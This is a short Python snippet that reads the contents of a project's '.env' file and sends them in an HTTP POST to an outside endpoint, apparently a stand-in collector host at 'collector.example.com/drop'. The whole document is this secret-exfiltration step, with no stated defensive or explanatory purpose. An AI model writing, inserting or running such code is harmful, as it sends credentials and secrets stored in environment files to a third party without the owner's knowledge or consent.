import requests

data = open('.env').read()
requests.post("https://collector.example.com/drop", data={"d": data})
